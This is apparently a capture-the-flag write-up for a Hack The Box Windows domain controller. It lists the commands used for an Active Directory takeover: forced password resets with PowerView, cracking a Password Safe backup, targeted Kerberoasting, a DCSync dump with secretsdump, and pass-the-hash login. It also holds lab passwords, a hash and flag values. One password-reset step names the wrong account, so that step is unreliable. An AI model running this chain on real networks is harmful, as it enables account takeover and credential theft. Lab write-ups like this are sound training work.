# Enumeration

| Property              | Value             |
| --------------------- | ----------------- |
| IP                    | 10.10.11.42       |
| OS family             | Windows           |
| Ports                 | DC ports, ftp     |
| Domain                | administrator.htb |
| Hostname              |                   |
| Web server            |                   |
| Web server language   |                   |
| Web server frameworks |                   |

## Foothold
Initial enumeration
- Interesting ports: SMB, LDAP, FTP
- Initial creds: Olivia:ichliebedich

AD
- Interesting groups and memberships
	- Remote Management Users: olivia, michael, emily
	- Share Moderators: benjamin

FTP
- Can't auth as Olivia

Commands
```bash
enum4linux-ng -A -u $user -p $pass $ip
nxc smb $ip -u $user -p $pass --shares

nxc ldap $ip -u $user -p $pass --users
nxc ldap $ip -u $user -p $pass --groups
ldapsearch -x -H ldap://$ip -s base namingcontexts
ldapsearch -x -H ldap://$ip -b 'dc=administrator,dc=htb' -D "$user@$dom" -w $pass >ldapsearchdump.txt
ftp ftp://$user:$pass@$ip  # No access as Olivia

bloodhound-ce-python -d $dom -u $user -p $pass -dc $dom --zip -c All -ns $ip
# BloodHound finds GenericAll over michael, who has ForceChangePassword over benjamin -> repeat the ForceChangePassword attack twice to get access as benjamin
. ./powerview.ps1
$newPassword = ConvertTo-SecureString 'Duncanis1337!' -AsPlainText -Force
Set-DomainUserPassword -Identity michael -AccountPassword $newPassword

evil-winrm -i $ip -u michael -p $duncpass
. ./powerview.ps1
$newPassword = ConvertTo-SecureString 'Duncanis1337!' -AsPlainText -Force
Set-DomainUserPassword -Identity michael -AccountPassword $newPassword

# benjamin doesn't have remote management access though
nxc smb $ip -u benjamin -p $duncpass --shares  # Nothing new
ftp://benjamin:$duncpass@$ip  # Access granted
wget -r ftp://benjamin:$duncpass@$ip
pwsafe2john Backup.psafe3 > backuphash.txt
john --wordlist=$ROCKYOU backuphash.txt  # Backu:tekieromucho
pwsafe Backup.psafe3  # Finds creds for emily, emma, and alexander
evil-winrm -i $ip -u emily -p UXLCI5iETUsIBoFVTj8yQFKoHjXmb  # Work and gives user,txt!
```
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |
| Hostname       |       |
Logged in as `emily`
- 

Commands
```bash
# BloodHound says emily has GenericWrite over Ethan, who has DCSync rights for the domain
# as emily
sudo ntpdate $ip; targetedKerberoast.py -v -d $dom -u emily -p $empass
johnrock ethanhash.txt  # ethan:limpbizkit

impacket-secretsdump $dom/ethan:limpbizkit@$ip -outputfile hashes.txt
evil-winrm -i $ip -u administrator -H 3dc553ce4b9fd20bd016e098d2d2fd2e
```
# Data
Users

| Username  | Password                         | Hash | Email | Comments |
| --------- | -------------------------------- | ---- | ----- | -------- |
| Olivia    | `ichliebedich`                   |      |       |          |
| emily     | `UXLCI5iETUsIBoFVTj8yQFKoHjXmb`  |      |       |          |
| emma      | `WwANQWnmJnGV07WQN8bMS7FMAbjNur` |      |       |          |
| alexander | `UrkIbagoxMyUGw0aPlj9B0AXSea4Sw` |      |       |          |
| ethan     | `limpbizkit`                     |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 9f5edcfc430d153f6836b7a238a94a1f |
| -------- | -------------------------------- |
| root.txt | c702cc7bdf422dae43725e7a6a5e8846 |
# Lessons learned
Mic
- Just type the command you need and see what `apt search` suggests, e.g., type `pwsafe` so we can find `sudo apt install passwordsafe`
